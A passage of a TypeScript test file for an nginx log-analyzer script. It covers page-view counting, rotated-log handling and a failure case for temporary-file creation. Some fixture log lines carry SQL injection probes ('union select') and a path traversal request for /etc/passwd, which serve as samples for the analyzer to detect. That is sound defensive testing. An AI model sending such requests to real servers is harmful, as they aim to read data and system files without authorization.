      // Not a page view: a redirect, an error, a crawler, a HEAD, another page, the API or another day.
      nginxLine('/law/725/', { status: 301 }),
      nginxLine('/law/missing', { status: 404 }),
      nginxLine('/', { status: 500 }),
      nginxLine('/', { userAgent: 'SentryUptimeBot/1.0' }),
      nginxLine('/law/1', { userAgent: 'Mozilla/5.0 (compatible; Googlebot/2.1)' }),
      nginxLine('/law/1', { userAgent: 'SomeCrawler/1.0' }),
      nginxLine('/law/1', { userAgent: 'Baiduspider' }),
      nginxLine('/').replace('"GET ', '"HEAD '),
      nginxLine('/law'),
      nginxLine('/law/1/extra'),
      nginxLine('/category/murphys-laws'),
      nginxLine('/api/v1/laws/1'),
      nginxLine('/', { date: YESTERDAY }),
      nginxLine('/law/1', { date: YESTERDAY }),
    ];
    const json = JSON.parse(runAnalyzer(sandbox(), lines, ['--format', 'json']).stdout);
    expect(json.pageViews).toEqual({ home: 3, law: 3 });
  });

  it.runIf(hasJq)('reports zero page views for a missing and for an empty access log', () => {
    for (const lines of [null, []]) {
      const json = JSON.parse(runAnalyzer(sandbox(), lines, ['--format', 'json']).stdout);
      expect(json.pageViews).toEqual({ home: 0, law: 0 });
    }
  });
});

describe('log-analyzer.sh reports one whole day from the rotated logs', () => {
  const write = (box: Sandbox, name: string, lines: string[]) => writeFileSync(path.join(box.root, name), `${lines.join('\n')}\n`);

  it('joins the day across the rotations and the current log, oldest first', () => {
    const box = sandbox();
    const early = nginxLine("/x?id=1' union select 1", { ip: '192.0.2.1' });
    const main = nginxLine("/x?id=2' union select 2", { ip: '192.0.2.2' });
    const late = nginxLine("/x?id=3' union select 3", { ip: '192.0.2.3' });
    writeFileSync(path.join(box.root, 'access.log.2.gz'), gzipSync(`${early}\n`));
    write(box, 'access.log.1', [nginxLine('/', { date: YESTERDAY }), main]);
    const report = runAnalyzer(box, [late]);
    expect(report.summary).toContain(totalRequests(3));
    expect(report.summary).toContain(`Access log figures cover ${TEST_DAY} (UTC)`);
    expect(sampleLines(sqlSection(report), '192.0.2.[123]')).toEqual([`  ${printed(early)}...`, `  ${printed(main)}...`, `  ${printed(late)}...`]);
    // Two or more files must not put a file name in front of the address.
    expect(report.stdout).toContain('  192.0.2.1: 1 requests');
  });

  it('fails instead of reporting a quiet day when it cannot create its temporary file', () => {
    const box = sandbox();
    write(box, 'access.log', [nginxLine('/x/../../etc/passwd')]);
    writeFileSync(path.join(box.bin, 'mktemp'), '#!/bin/sh\nexit 1\n', { mode: 0o755 });
    const script = install(box, 'log-analyzer.sh', readFileSync(path.join(scriptsDir, 'log-analyzer.sh'), 'utf8'), { withHelper: false });
    const result = runFile(script, [], box, {
      PATH: `${box.bin}:/usr/bin:/bin`,
      LOG_ANALYZER_DATE: TEST_DAY,
      NGINX_ACCESS_LOG: path.join(box.root, 'access.log'),
      LOG_ANALYZER_LOG: path.join(box.root, 'log-analyzer.log'),
    });
    expect(result.status).toBe(1);
    expect(result.stderr).toContain('cannot create a temporary file');
    expect(result.stdout).not.toContain('No security issues detected');
  });

  it('reads access.log.1 when there is no current log', () => {
    const box = sandbox();
    write(box, 'access.log.1', [nginxLine('/'), nginxLine('/law/1')]);
    const report = runAnalyzer(box, null);
    expect(report.summary).toContain(totalRequests(2));
    expect(report.stdout).not.toContain('Nginx access log not found');
  });

  it('reports the previous UTC day when no day is given', () => {
    const box = sandbox();
    const months = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    const stamp = (daysAgo: number) => {
      const day = new Date(Date.now() - daysAgo * 86_400_000);
      return `${String(day.getUTCDate()).padStart(2, '0')}/${months[day.getUTCMonth()]}/${day.getUTCFullYear()}`;
    };
    write(box, 'access.log.1', [nginxLine('/', { date: stamp(1) }), nginxLine('/', { date: stamp(2) })]);
    const report = runAnalyzer(box, [nginxLine('/', { date: stamp(0) })], [], { LOG_ANALYZER_DATE: '' });
    expect(report.summary).toContain(`Total requests on ${stamp(1)}: 1\n`);
  });
});
